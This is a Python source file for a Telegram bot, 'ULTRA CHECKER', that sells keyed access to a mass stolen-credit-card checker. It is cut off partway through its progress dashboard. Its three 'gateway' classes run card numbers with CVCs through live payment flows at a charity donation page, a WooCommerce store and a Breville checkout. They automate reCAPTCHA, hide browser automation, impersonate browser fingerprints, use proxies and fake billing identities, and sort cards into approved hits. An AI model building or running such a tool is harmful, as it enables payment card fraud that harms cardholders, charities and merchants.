#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║   ULTRA CHECKER — PREMIUM EDITION                            ║
║   Made with 💎 by @ULTRA_BHAI                                ║
║   Auto Key Drop • Mass Checker • 3 Gateways • Free Trial     ║
╚══════════════════════════════════════════════════════════════╝
"""

import asyncio, os, re, sys, uuid, json, time, random, logging, base64
from datetime import datetime, timezone
from typing import Optional, List, Dict, Tuple
from collections import deque

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters
)

# ─────────────────────────────────────────────────────────────
# BRANDING & CONFIG
# ─────────────────────────────────────────────────────────────
OWNER = "@ULTRA_BHAI"
BOT_NAME = "ULTRA CHECKER"
FOOTER = f"\n\n<i>— Made with 💎 by {OWNER}</i>"

BOT_TOKEN = os.getenv("BOT_TOKEN", "PUT_YOUR_BOT_TOKEN_HERE")
ADMIN_IDS = {int(x) for x in os.getenv("ADMIN_IDS", "").split(",") if x.strip().isdigit()}

logging.basicConfig(format="%(asctime)s [%(levelname)s] %(name)s: %(message)s", level=logging.INFO)
log = logging.getLogger("ultrabot")

DEFAULT_WORKERS = 4
MAX_WORKERS = 12
MAX_CARDS_PER_BATCH = 10000
QUEUE_DELAY = 0.15
MASS_UPDATE_INTERVAL = 1.5
CHECK_TIMEOUT = 55
RECAPTCHA_CACHE_TTL = 240

# FREE TRIAL
FREE_CC_LIMIT = 5

# AUTO DAILY KEY DROP
AUTO_DROP_ENABLED = True
AUTO_DROP_INTERVAL_HOURS = 5
AUTO_DROP_KEY_COUNT = 10
AUTO_DROP_KEY_TTL_HOURS = 5
AUTO_DROP_PUBLIC = True
AUTO_DROP_ONE_PER_USER = True

HITS_DIR = "hits"
STATE_FILE = "user_state.json"
KEYS_FILE = "keys.json"
DROP_STATE_FILE = "drop_state.json"
os.makedirs(HITS_DIR, exist_ok=True)

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS or not ADMIN_IDS

# ─────────────────────────────────────────────────────────────
# KEY + DROP STATE
# ─────────────────────────────────────────────────────────────
KEY_PREFIX = "ULTRA"
KEY_BIND_TO_USER = True
KEY_GRACE_PERIOD = 0

def load_keys() -> Dict[str, dict]:
    if not os.path.exists(KEYS_FILE): return {}
    try:
        with open(KEYS_FILE, "r", encoding="utf-8") as f: return json.load(f)
    except Exception: return {}

def save_keys(keys: Dict[str, dict]):
    try:
        with open(KEYS_FILE, "w", encoding="utf-8") as f: json.dump(keys, f, indent=2)
    except Exception as e: log.warning("Keys save fail: %s", e)

KEYS: Dict[str, dict] = load_keys()

DROP_STATE_DEFAULT = {"cycle": 0, "last_drop_ts": 0, "next_drop_ts": 0, "last_cycle_keys": []}

def load_drop_state() -> dict:
    if not os.path.exists(DROP_STATE_FILE): return dict(DROP_STATE_DEFAULT)
    try:
        with open(DROP_STATE_FILE, "r", encoding="utf-8") as f:
            return {**DROP_STATE_DEFAULT, **json.load(f)}
    except Exception: return dict(DROP_STATE_DEFAULT)

def save_drop_state(state: dict):
    try:
        with open(DROP_STATE_FILE, "w", encoding="utf-8") as f: json.dump(state, f, indent=2)
    except Exception as e: log.warning("Drop state save fail: %s", e)

DROP_STATE = load_drop_state()

def generate_key_str() -> str:
    def seg(): return uuid.uuid4().hex[:4].upper()
    return f"{KEY_PREFIX}-{seg()}-{seg()}-{seg()}"

def create_key(days: int = 0, ttl_seconds: int = 0, auto_drop: bool = False, cycle: int = 0) -> str:
    key = generate_key_str(); now = time.time()
    if ttl_seconds:
        exp = now + ttl_seconds; days_label = ttl_seconds / 86400
    else:
        exp = now + days * 86400; days_label = days
    KEYS[key] = {"expires": exp, "created": now, "used_by": None,
                 "days": days_label, "auto_drop": auto_drop, "cycle": cycle}
    save_keys(KEYS)
    return key

def revoke_key(key: str) -> bool:
    if key in KEYS:
        del KEYS[key]; save_keys(KEYS); return True
    return False

def revoke_user_keys(uid: int) -> int:
    count = 0
    for k in list(KEYS.keys()):
        if KEYS[k].get("used_by") == uid:
            del KEYS[k]; count += 1
    if count: save_keys(KEYS)
    return count

def cleanup_expired_keys():
    now = time.time(); removed = 0
    for k in list(KEYS.keys()):
        if now > KEYS[k]["expires"] + KEY_GRACE_PERIOD:
            del KEYS[k]; removed += 1
    if removed: save_keys(KEYS)
    return removed

def redeem_key(key: str, uid: int) -> Tuple[bool, str]:
    key = key.strip().upper()
    if key not in KEYS: return False, "❌ Invalid key."
    info = KEYS[key]; now = time.time()
    if now > info["expires"] + KEY_GRACE_PERIOD:
        del KEYS[key]; save_keys(KEYS)
        return False, "❌ Key expired."
    used_by = info.get("used_by")
    if KEY_BIND_TO_USER and used_by and used_by != uid:
        return False, "❌ Key already bound to another user."
    if used_by is None:
        info["used_by"] = uid; save_keys(KEYS)
        return True, f"✅ Key redeemed! Expires: {time_left_str(info['expires'])}"
    return True, f"✅ Already yours. Expires: {time_left_str(info['expires'])}"

def claim_public_key(uid: int) -> Tuple[bool, str]:
    if not AUTO_DROP_PUBLIC: return False, "❌ Public pool disabled."
    now = time.time(); cycle = DROP_STATE.get("cycle", 0)
    if AUTO_DROP_ONE_PER_USER:
        for k, info in KEYS.items():
            if info.get("used_by") == uid and info.get("cycle") == cycle and info.get("auto_drop"):
                return True, f"✅ Aapke paas key hai: <code>{k}</code>\n⏳ Valid: {time_left_str(info['expires'])}"
    candidates = [(k, info) for k, info in KEYS.items()
                  if info.get("auto_drop") and info.get("used_by") is None
                  and info.get("cycle") == cycle and now <= info["expires"] + KEY_GRACE_PERIOD]
    if not candidates:
        candidates = [(k, info) for k, info in KEYS.items()
                      if info.get("auto_drop") and info.get("used_by") is None
                      and now <= info["expires"] + KEY_GRACE_PERIOD]
    if not candidates:
        return False, f"⏳ Stock khatam. Next drop: <b>{time_left_str(DROP_STATE.get('next_drop_ts', now))}</b> mein"
    candidates.sort(key=lambda x: x[1]["created"])
    key, info = candidates[0]
    info["used_by"] = uid; save_keys(KEYS)
    return True, f"🎉 <b>Key mil gayi!</b>\n\n🔑 <code>{key}</code>\n⏳ Valid: <b>{time_left_str(info['expires'])}</b>\n\nAb unlimited check karo!"

def user_active_key(uid: int) -> Optional[str]:
    now = time.time()
    for k, info in KEYS.items():
        if info.get("used_by") == uid and now <= info["expires"] + KEY_GRACE_PERIOD:
            return k
    return None

def time_left_str(ts: float) -> str:
    left = ts - time.time()
    if left <= 0: return "expired"
    if left < 60: return f"{int(left)}s"
    if left < 3600: return f"{int(left//60)}m"
    if left < 86400: return f"{int(left//3600)}h{int((left%3600)//60)}m"
    return f"{int(left//86400)}d{int((left%86400)//3600)}h"

# ─────────────────────────────────────────────────────────────
# AUTO DROP CYCLE
# ─────────────────────────────────────────────────────────────
def run_drop_cycle(force: bool = False) -> List[str]:
    now = time.time(); cleanup_expired_keys()
    if not force and DROP_STATE.get("next_drop_ts", 0) > now: return []
    DROP_STATE["cycle"] = DROP_STATE.get("cycle", 0) + 1
    cycle = DROP_STATE["cycle"]
    ttl_sec = AUTO_DROP_KEY_TTL_HOURS * 3600
    keys = [create_key(ttl_seconds=ttl_sec, auto_drop=True, cycle=cycle)
            for _ in range(AUTO_DROP_KEY_COUNT)]
    DROP_STATE["last_drop_ts"] = now
    DROP_STATE["next_drop_ts"] = now + AUTO_DROP_INTERVAL_HOURS * 3600
    DROP_STATE["last_cycle_keys"] = keys
    save_drop_state(DROP_STATE)
    log.info("DROP cycle #%d: %d keys", cycle, len(keys))
    return keys

def public_stock_count() -> int:
    now = time.time(); cycle = DROP_STATE.get("cycle", 0); count = 0
    for k, info in KEYS.items():
        if (info.get("auto_drop") and info.get("used_by") is None
                and info.get("cycle") == cycle
                and now <= info["expires"] + KEY_GRACE_PERIOD):
            count += 1
    return count

def stock_line() -> str:
    stock = public_stock_count()
    next_ts = DROP_STATE.get("next_drop_ts", 0)
    wait = time_left_str(next_ts) if next_ts > time.time() else "soon"
    return f"📦 Stock: <b>{stock}/{AUTO_DROP_KEY_COUNT}</b>  •  ⏳ Next drop: <b>{wait}</b>"

# ─────────────────────────────────────────────────────────────
# USER STATE
# ─────────────────────────────────────────────────────────────
DEFAULT_STATE = {
    "workers": DEFAULT_WORKERS, "gateways": ["dr", "woo", "ady"],
    "proxy": None, "filter": None, "banned": False,
    "total_checks": 0, "total_approved": 0, "sessions": 0,
    "free_used": 0, "last_cycle_claimed": 0,
}

def load_state() -> Dict[int, dict]:
    if not os.path.exists(STATE_FILE): return {}
    try:
        with open(STATE_FILE, "r", encoding="utf-8") as f: raw = json.load(f)
        return {int(k): {**DEFAULT_STATE, **v} for k, v in raw.items()}
    except Exception: return {}

def save_state(state: Dict[int, dict]):
    try:
        with open(STATE_FILE, "w", encoding="utf-8") as f:
            json.dump({str(k): v for k, v in state.items()}, f, indent=2)
    except Exception as e: log.warning("Save fail: %s", e)

USER_STATE = load_state()

def get_state(uid: int) -> dict:
    if uid not in USER_STATE:
        USER_STATE[uid] = dict(DEFAULT_STATE)
    else:
        for k, v in DEFAULT_STATE.items(): USER_STATE[uid].setdefault(k, v)
    return USER_STATE[uid]

# ─────────────────────────────────────────────────────────────
# ACCESS + FREE LIMIT
# ─────────────────────────────────────────────────────────────
def check_access(uid: int, need_cards: int = 1) -> Tuple[bool, str, int]:
    if is_admin(uid): return True, "admin", -1
    key = user_active_key(uid)
    if key: return True, f"key:{key[:8]}...", -1
    st = get_state(uid); used = st.get("free_used", 0)
    remaining = FREE_CC_LIMIT - used
    if remaining <= 0: return False, "free_limit_reached", 0
    if need_cards > remaining: return False, f"only_{remaining}_left", remaining
    return True, "free", remaining

def consume_free(uid: int, cards: int):
    if is_admin(uid) or user_active_key(uid): return
    st = get_state(uid); st["free_used"] = st.get("free_used", 0) + cards
    save_state(USER_STATE)

def free_status_line(uid: int) -> str:
    if is_admin(uid): return "👑 Admin — Unlimited"
    if user_active_key(uid): return "💎 Key active — Unlimited"
    st = get_state(uid); used = st.get("free_used", 0)
    rem = max(0, FREE_CC_LIMIT - used)
    return f"🎁 Free trial: <b>{rem}/{FREE_CC_LIMIT}</b>"

# ─────────────────────────────────────────────────────────────
# CARD UTILS
# ─────────────────────────────────────────────────────────────
CARD_RE = re.compile(r"(\d{12,19})\D+(\d{1,2})\D+(\d{2,4})\D+(\d{3,4})")

def luhn_ok(number: str) -> bool:
    digits = [int(d) for d in number]; rev = digits[::-1]
    return sum((d*2-9 if d*2>9 else d*2) if i%2 else d for i,d in enumerate(rev)) % 10 == 0

def detect_brand(number: str) -> str:
    if number.startswith('4'): return "visa"
    if number[:2] in ('51','52','53','54','55'): return "mc"
    if 2221 <= int(number[:4] or 0) <= 2720: return "mc"
    if number[:2] in ('34','37'): return "amex"
    if number.startswith('6011') or number.startswith('65'): return "discover"
    if number.startswith('35'): return "jcb"
    if number.startswith('62'): return "unionpay"
    return "unknown"

def parse_card(raw: str) -> Optional[dict]:
    m = CARD_RE.search(raw.strip())
    if not m: return None
    number, month, year, cvc = m.groups()
    mi = int(month)
    if not 1 <= mi <= 12: return None
    y = int(year); yf = 2000 + y if y < 100 else y
    if yf < 2024 or yf > 2045: return None
    return {"raw": f"{number}|{mi:02d}|{str(yf)[-2:]}|{cvc}",
            "number": number, "month": f"{mi:02d}", "year2": str(yf)[-2:], "year4": str(yf),
            "cvc": cvc, "bin": number[:6], "masked": f"{number[:6]}••••{number[-4:]}",
            "brand": detect_brand(number), "luhn": luhn_ok(number)}

def parse_many(text: str, dedup: bool = True) -> List[dict]:
    seen, out = set(), []
    for line in text.splitlines():
        c = parse_card(line)
        if not c: continue
        if dedup and c["raw"] in seen: continue
        seen.add(c["raw"]); out.append(c)
    return out[:MAX_CARDS_PER_BATCH]

def normalize_proxy(proxy_str: Optional[str]) -> Optional[dict]:
    if not proxy_str: return None
    if "://" in proxy_str: return {"url": proxy_str}
    parts = proxy_str.split(":")
    if len(parts) == 2: return {"url": f"http://{parts[0]}:{parts[1]}"}
    if len(parts) == 4: return {"url": f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"}
    return None

# ─────────────────────────────────────────────────────────────
# RECAPTCHA CACHE
# ─────────────────────────────────────────────────────────────
RECAPTCHA_CACHE: Dict[str, Tuple[str, List[dict], float]] = {}

def recaptcha_cached(cls_ref):
    key = cls_ref.NAME; cached = RECAPTCHA_CACHE.get(key)
    if cached and time.time() - cached[2] < RECAPTCHA_CACHE_TTL:
        return cached[0], cached[1]
    token, cookies = cls_ref._recaptcha_token()
    if token: RECAPTCHA_CACHE[key] = (token, cookies, time.time())
    return token, cookies

# ─────────────────────────────────────────────────────────────
# GATEWAYS
# ─────────────────────────────────────────────────────────────
from curl_cffi import requests as cf_requests
import requests as py_requests
from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.backends import default_backend

class StripeDR:
    NAME = "STRIPE_DR"
    PAGE = 'https://donate.directrelief.org/give/647931'
    CAMPAIGN = '647931'
    STRIPE_KEY = 'pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz'
    RECAPTCHA_KEY = '6LcwtHkpAAAAABHUXtvKCZQ645083zUdeimy8NlP'
    GATEWAY_ID = '36031'; DESIGNATION_ID = 179267; APPLICATION_ID = '23603'; AMOUNT = 1

    @classmethod
    def _stripe_id(cls): return str(uuid.uuid4()) + uuid.uuid4().hex[:6]

    @classmethod
    def _headers(cls):
        v = random.randint(130, 152)
        return {'accept-language': 'en-US,en;q=0.9',
                'sec-ch-ua': f'"Chromium";v="{v}", "Not?A_Brand";v="24", "Google Chrome";v="{v}"',
                'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"',
                'user-agent': f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36'}

    @classmethod
    def _recaptcha_token(cls):
        try:
            from playwright.sync_api import sync_playwright
            with sync_playwright() as p:
                browser = p.chromium.launch(channel="chrome", headless=True, args=['--disable-blink-features=AutomationControlled'])
                ctx = browser.new_context(user_agent=cls._headers()['user-agent'], locale='en-US', viewport={'width':1366,'height':900})
                ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined})")
                pg = ctx.new_page(); pg.goto(cls.PAGE, wait_until='domcontentloaded', timeout=90000)
                pg.wait_for_timeout(1000)
                pg.add_script_tag(url=f'https://www.google.com/recaptcha/enterprise.js?render={cls.RECAPTCHA_KEY}')
                pg.wait_for_function("() => window.grecaptcha && window.grecaptcha.enterprise", timeout=60000)
                token = pg.evaluate("""async (k) => new Promise(r => {
                    grecaptcha.enterprise.ready(async () => {
                        try { r(await grecaptcha.enterprise.execute(k, {action:'DONATE'})); } catch { r(null); }
                    }); setTimeout(()=>r(null), 45000);
                })""", cls.RECAPTCHA_KEY)
                cookies = ctx.cookies(); browser.close()
                return token, cookies
        except Exception: return None, []

    @classmethod
    def check(cls, card, proxy=None):
        h = cls._headers(); token, cookies = recaptcha_cached(cls)
        if not token: return {"status":"DECLINED","gateway":cls.NAME,"message":"recaptcha failed"}
        s = cf_requests.Session(impersonate="chrome")
        if proxy: s.proxies = {"http": proxy["url"], "https": proxy["url"]}
        for c in cookies:
            dom = (c.get('domain') or '').lstrip('.')
            if 'directrelief.org' in dom or c.get('name') == '_GRECAPTCHA':
                s.cookies.set(c['name'], c['value'], domain=dom or None)
        try:
            s.get(cls.PAGE, headers={**h, 'accept':'text/html,*/*;q=0.8'}, timeout=30)
            if not s.cookies.get('CSRF-TOKEN'):
                s.get(f'https://donate.directrelief.org/frs-api/campaign/{cls.CAMPAIGN}', headers={**h, 'referer':cls.PAGE}, timeout=30)
            csrf = s.cookies.get('CSRF-TOKEN','')
            src = s.post('https://api.stripe.com/v1/sources',
                headers={**h,'accept':'application/json','content-type':'application/x-www-form-urlencoded','origin':'https://js.stripe.com','referer':'https://js.stripe.com/'},
                data={'referrer':'https://donate.directrelief.org','type':'card','card[number]':card['number'],'card[cvc]':card['cvc'],'card[exp_month]':card['month'],'card[exp_year]':card['year2'],'guid':cls._stripe_id(),'muid':cls._stripe_id(),'sid':cls._stripe_id(),'key':cls.STRIPE_KEY}, timeout=30)
            sd = src.json()
            if src.status_code != 200 or not sd.get('id'):
                return {"status":"DECLINED","gateway":cls.NAME,"message":(sd.get('error') or {}).get('message','source fail')}
            if sd.get('status') not in (None, 'chargeable'):
                return {"status":"DECLINED","gateway":cls.NAME,"message":f"rejected ({sd.get('status')})"}
            payload = {'payment':{'raw_currency_code':'USD','stripe':{'status':'ready','source':sd},'method':'Stripe','gateway':{'id':cls.GATEWAY_ID,'name':'STRIPE','status':'ACTIVE','currency':'USD'}},
                       'frequency':'one-time','items':[{'type':'donation','product_name':'Donation','raw_final_price':cls.AMOUNT}],
                       'designation_id':cls.DESIGNATION_ID,'application_id':cls.APPLICATION_ID,
                       'billing_address1':'21420 N 14th Ave','billing_city':'Phoenix','billing_state':'AZ','billing_postal_code':'85027','billing_country':'US',
                       'member_name':'adam pro','member_email_address':'carterloius@hotmail.com','member_phone':'9876567876',
                       'token':token,'idempotency_key':str(uuid.uuid4()),'billing_first_name':'adam','billing_last_name':'pro','fee_on_top':True}
            r = s.post(f'https://donate.directrelief.org/frs-api/campaign/{cls.CAMPAIGN}/checkout',
                headers={**h,'accept':'application/json','content-type':'application/json;charset=UTF-8','origin':'https://donate.directrelief.org','referer':cls.PAGE,'x-xsrf-token':csrf}, json=payload, timeout=30)
            if r.status_code in (200,201): return {"status":"APPROVED","gateway":cls.NAME,"message":r.text[:200]}
            return {"status":"DECLINED","gateway":cls.NAME,"message":f"HTTP {r.status_code} {r.text[:200]}"}
        except Exception as e: return {"status":"DECLINED","gateway":cls.NAME,"message":f"err: {str(e)[:180]}"}

class WooPkyboo:
    NAME = "WOO_PKYBOO"; LINK = "https://pkyboo.com"
    DECLINE_MSGS = ('Your card was declined.', 'Your card could not be set up for future usage.', 'Your card number is incorrect.', 'Your card has expired.', 'Your CVC number is incorrect.')

    @staticmethod
    def _find(pat, txt): m = re.search(pat, txt); return m.group(1) if m else None

    @classmethod
    def check(cls, card, proxy=None):
        try:
            ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'
            s = py_requests.Session(); s.headers['user-agent'] = ua
            if proxy: s.proxies = {"http": proxy["url"], "https": proxy["url"]}
            page = s.get(f'{cls.LINK}/my-account/', timeout=20).text
            nonce = cls._find(r'name="woocommerce-register-nonce" value="(.*?)"', page)
            if not nonce: return {"status":"DECLINED","gateway":cls.NAME,"message":"Page not found"}
            s.post(f'{cls.LINK}/my-account/', data={'username':f'u_{uuid.uuid4().hex[:8]}','email':f'u_{uuid.uuid4().hex[:8]}@gmail.com','password':f'P_{uuid.uuid4().hex[:8]}!','woocommerce-register-nonce':nonce,'register':'Register'}, timeout=20)
            page = s.get(f'{cls.LINK}/my-account/add-payment-method/', timeout=20).text
            pk = cls._find(r'(pk_live_[A-Za-z0-9_-]+)', page)
            if not pk: return {"status":"DECLINED","gateway":cls.NAME,"message":"Registration failed"}
            acct_id = cls._find(r'(acct_[A-Za-z0-9_-]+)', page)
            acct = f'&_stripe_account={acct_id}' if acct_id else ''
            ajax_nonce = cls._find(r'"createAndConfirmSetupIntentNonce":"(.*?)"', page) or cls._find(r'"createSetupIntentNonce":"(.*?)"', page)
            if not ajax_nonce: return {"status":"DECLINED","gateway":cls.NAME,"message":"ajax nonce missing"}
            sr = s.post('https://api.stripe.com/v1/payment_methods',
                headers={'accept':'application/json','content-type':'application/x-www-form-urlencoded','origin':'https://js.stripe.com','referer':'https://js.stripe.com/','user-agent':ua},
                data={'type':'card','card[number]':card['number'],'card[cvc]':card['cvc'],'card[exp_year]':card['year4'],'card[exp_month]':card['month'],'allow_redisplay':'unspecified','billing_details[address][postal_code]':'10080','billing_details[address][country]':'US','key':f'{pk}{acct}'}, timeout=20).json()
            pid = sr.get('id')
            if not pid: return {"status":"DECLINED","gateway":cls.NAME,"message":"payment_method fail"}
            r = s.post(f'{cls.LINK}/wp-admin/admin-ajax.php',
                headers={'content-type':'application/x-www-form-urlencoded','referer':f'{cls.LINK}/my-account/add-payment-method/','origin':cls.LINK,'user-agent':ua},
                data={'action':'wc_stripe_create_and_confirm_setup_intent','wc-stripe-payment-method':pid,'wc-stripe-payment-type':'card','_ajax_nonce':ajax_nonce}, timeout=20)
            try: payload = r.json()
            except: payload = {}
            if payload.get('success') is True: return {"status":"APPROVED","gateway":cls.NAME,"message":"setup intent succeeded"}
            msg = ((payload.get('data') or {}).get('error') or {}).get('message')
            if msg: return {"status":"DECLINED","gateway":cls.NAME,"message":msg}
            for t in cls.DECLINE_MSGS:
                if t in r.text: return {"status":"DECLINED","gateway":cls.NAME,"message":t}
            return {"status":"DECLINED","gateway":cls.NAME,"message":(r.text or 'Empty')[:200]}
        except Exception as e: return {"status":"DECLINED","gateway":cls.NAME,"message":f"err: {str(e)[:180]}"}

class AdyenBreville:
    NAME = "ADYEN_BREVILLE"
    PAGE_URL = 'https://www.breville.com/transaction/en-us/checkout'
    ADYEN_ORIGIN = 'https://checkoutshopper-live.adyen.com'
    UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36'
    BILLING = {'firstName':'json','lastName':'dot','streetName':'155 East 34th Street','streetNumber':'155','additionalStreetInfo':'','city':'New York','state':'NY','postalCode':'10016','country':'US','phone':'+12125550123','email':'jsonpro90967@gmail.com'}
    SKU = 'PSC-VBC-0610'; CLIENT_KEY = 'live_SDUD7JM5ZRHFNA7BBNZBHLQVVUUS2U3U'
    AUTH_URL = 'https://api.foodthinkers.com/commercetools/oauth/anonymous'

    @classmethod
    def _b64(cls, b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
    @classmethod
    def _parse_key(cls, raw): exp_hex, mod_hex = raw.split('|'); return RSAPublicNumbers(int(exp_hex,16), int(mod_hex,16)).public_key(default_backend())
    @classmethod
    def _cse(cls, field, value, pub):
        t = datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%S.000Z')
        pt = json.dumps({field:value, 'generationtime':t}, separators=(',',':')).encode()
        hdr = b'{"alg":"RSA-OAEP-256","enc":"A256GCM","version":"1"}'; eh = cls._b64(hdr)
        cek = os.urandom(32); iv = os.urandom(12)
        ecek = pub.encrypt(cek, asym_padding.OAEP(mgf=asym_padding.MGF1(hashes.SHA256()), algorithm=hashes.SHA256(), label=None))
        ct_tag = AESGCM(cek).encrypt(iv, pt, eh.encode('ascii')); ct, tag = ct_tag[:-16], ct_tag[-16:]
        return f'{eh}.{cls._b64(ecek)}.{cls._b64(iv)}.{cls._b64(ct)}.{cls._b64(tag)}'

    @classmethod
    def _encrypt_card(cls, card, pub):
        return {'encryptedCardNumber': cls._cse('number', card['number'], pub),
                'encryptedExpiryMonth': cls._cse('expiryMonth', card['month'], pub),
                'encryptedExpiryYear': cls._cse('expiryYear', card['year4'], pub),
                'encryptedSecurityCode': cls._cse('cvc', card['cvc'], pub)}

    @classmethod
    def _fetch_adyen_key(cls, s):
        try:
            r = s.get(f'{cls.ADYEN_ORIGIN}/checkoutshopper/v1/clientKeys/{cls.CLIENT_KEY}', headers={'accept':'application/json'}, timeout=15)
            if r.status_code == 200:
                m = re.search(r'10001\|[0-9A-Fa-f]{400,}', r.json().get('publicKey','') or '')
                if m: return cls._parse_key(m.group(0))
        except Exception: pass
        origin_b64 = base64.b64encode(b'https://www.breville.com').rstrip(b'=').decode()
        try:
            r = s.get(f'{cls.ADYEN_ORIGIN}/checkoutshopper/securedfields/{cls.CLIENT_KEY}/5.3.0/securedFields.html?type=card&d={origin_b64}', timeout=15)
            if r.status_code == 200:
                m = re.search(r'adyen\.key\s*=\s*"(10001\|[0-9A-Fa-f]+)"', r.text)
                if m: return cls._parse_key(m.group(1))
        except Exception: pass
        return None

    @classmethod
    def check(cls, card, proxy=None):
        try:
            s = cf_requests.Session(impersonate="chrome146")
            if proxy: s.proxies = {"http": proxy["url"], "https": proxy["url"]}
            r = s.post(cls.AUTH_URL, headers={'accept':'application/json, text/plain, */*','content-type':'application/json'}, data='{}', timeout=15)
            if r.status_code not in (200,201): return {"status":"DECLINED","gateway":cls.NAME,"message":"auth failed"}
            body = r.json()
            if isinstance(body, str): body = json.loads(body)
            at = body.get('access_token'); rt = body.get('refresh_token','')
            if not at: return {"status":"DECLINED","gateway":cls.NAME,"message":"no token"}
            key = cls._fetch_adyen_key(s)
            if not key: return {"status":"DECLINED","gateway":cls.NAME,"message":"adyen key missing"}
            enc = cls._encrypt_card(card, key)
            corr = f'TOF_{uuid.uuid4()}'
            cr = s.post('https://api.foodthinkers.com/cartCheckout/updateCart',
                headers={'accept':'application/json','content-type':'application/json','authorization':f'Bearer {at}','x-correlation-id':corr,'origin':'https://www.breville.com','referer':'https://www.breville.com/'},
                json={'accessToken':at,'refreshToken':rt,'webChannel':'breville-web-us','x-correlation-id':corr,'actions':[{'action':'addLineItem','sku':cls.SKU,'quantity':1,'supplyChannel':{'typeId':'channel','key':'breville-web-us'},'distributionChannel':{'typeId':'channel','key':'breville-web-us'}}],'currency':'USD','country':'US','locale':'en-US','store':{'key':'breville-web-us','typeId':'store'}}, timeout=20)
            try:
                b = cr.json(); ncart = b.get('normalizedCart') or {}; cart_id = ncart.get('id') or b.get('cartId') or str(uuid.uuid4())
                at = b.get('accessToken') or at; rt = b.get('refreshToken') or rt
            except Exception: cart_id = str(uuid.uuid4())
            pay_info = {'returnUrl':'https://www.breville.com/transaction/en-us/checkout','channel':'Web','merchantAccount':'BrevilleECOM',
                        'shopperEmail':cls.BILLING['email'],'shopperReference':f'{int(time.time()*1000)}{cls.BILLING["email"]}',
                        'shopperLocale':'en-US','shopperInteraction':'Ecommerce','shopperName':{'firstName':cls.BILLING['firstName'],'lastName':cls.BILLING['lastName']},
                        'telephoneNumber':cls.BILLING['phone'],'origin':'https://www.breville.com','recurring':{'contract':'RECURRING'},'additionalData':{'authorisationType':'PreAuth'},'countryCode':'US',
                        'billingAddress':{**cls.BILLING,'id':None,'region':None},
                        'paymentMethod':{'type':'scheme','holderName':f"{cls.BILLING['firstName']} {cls.BILLING['lastName']}",**enc,'brand':card['brand']},
                        'browserInfo':{'acceptHeader':'*/*','colorDepth':24,'language':'en-US','javaEnabled':False,'screenHeight':1080,'screenWidth':1920,'userAgent':cls.UA,'timeZoneOffset':300}}
            pay_corr = f'{cart_id}_{uuid.uuid4()}'
            pr = s.post('https://api.foodthinkers.com/cartCheckout/payment',
                headers={'accept':'application/json','content-type':'application/json','authorization':f'Bearer {at}','x-correlation-id':pay_corr,'origin':'https://www.breville.com','referer':'https://www.breville.com/'},
                json={'accessToken':at,'refreshToken':rt,'webChannel':'breville-web-us','x-correlation-id':pay_corr,'cartId':cart_id,'locale':'en-US','currencyCode':'USD','getPaymentMethodsRequest':'{"countryCode":"us","shopperLocale":"en-US"}','paymentInfo':[pay_info]}, timeout=30)
            try: pb = pr.json()
            except: pb = {}
            if isinstance(pb, dict):
                if pb.get('orderNumber'): return {"status":"APPROVED","gateway":cls.NAME,"message":f"order {pb['orderNumber']}"}
                if pb.get('locationRedirect'): return {"status":"APPROVED","gateway":cls.NAME,"message":"3DS redirect required (valid card)"}
                pi = pb.get('paymentInfo') or {}
                for p in (pi.get('payments') or []):
                    rc = str(p.get('resultCode') or '').upper()
                    if rc in ('AUTHORISED','AUTHORIZED','APPROVED'): return {"status":"APPROVED","gateway":cls.NAME,"message":rc}
                return {"status":"DECLINED","gateway":cls.NAME,"message":str(pb.get('refusalReason') or pb.get('errorCode') or pb)[:200]}
            return {"status":"DECLINED","gateway":cls.NAME,"message":"empty"}
        except Exception as e: return {"status":"DECLINED","gateway":cls.NAME,"message":f"err: {str(e)[:180]}"}

GATEWAYS = {"dr": StripeDR, "woo": WooPkyboo, "ady": AdyenBreville}

# ─────────────────────────────────────────────────────────────
# ASYNC WRAP & MASS SESSION
# ─────────────────────────────────────────────────────────────
async def check_one(gateway_cls, card, proxy=None):
    loop = asyncio.get_running_loop()
    try:
        return await asyncio.wait_for(loop.run_in_executor(None, gateway_cls.check, card, proxy), timeout=CHECK_TIMEOUT)
    except asyncio.TimeoutError:
        return {"status":"DECLINED","gateway":gateway_cls.NAME,"message":"timeout"}

class MassSession:
    def __init__(self, user_id: int, cards: List[dict], gateways: List[str], proxy=None, filter_brand=None):
        self.user_id = user_id; self.cards = cards; self.gateways = gateways; self.proxy = proxy; self.filter_brand = filter_brand
        self.total_checks = len(cards) * len(gateways); self.done = 0; self.approved: List[str] = []; self.declined = 0; self.errors = 0
        self.start = time.time(); self.cancelled = False; self.lock = asyncio.Lock()
        self.hit_lines: List[str] = []; self.recent_hits = deque(maxlen=5); self.cpm_history = deque(maxlen=10); self.dash_msg = None

    def cpm(self):
        elapsed = max(1, time.time() - self.start); cur = int(self.done / elapsed * 60); self.cpm_history.append(cur)
        return int(sum(self.cpm_history) / len(self.cpm_history))

    def eta(self):
        rem = self.total_checks - self.done; cpm = self.cpm() or 1; secs = int(rem / cpm * 60)
        return f"{secs}s" if secs < 60 else f"{secs//60}m{secs%60}s"

    def dashboard(self):
        bar_len = 20; pct = (self.done / self.total_checks) * 100 if self.total_checks else 0
        bar = "█" * int(bar_len * pct / 100) + "░" * (bar_len - int(bar_len * pct / 100))
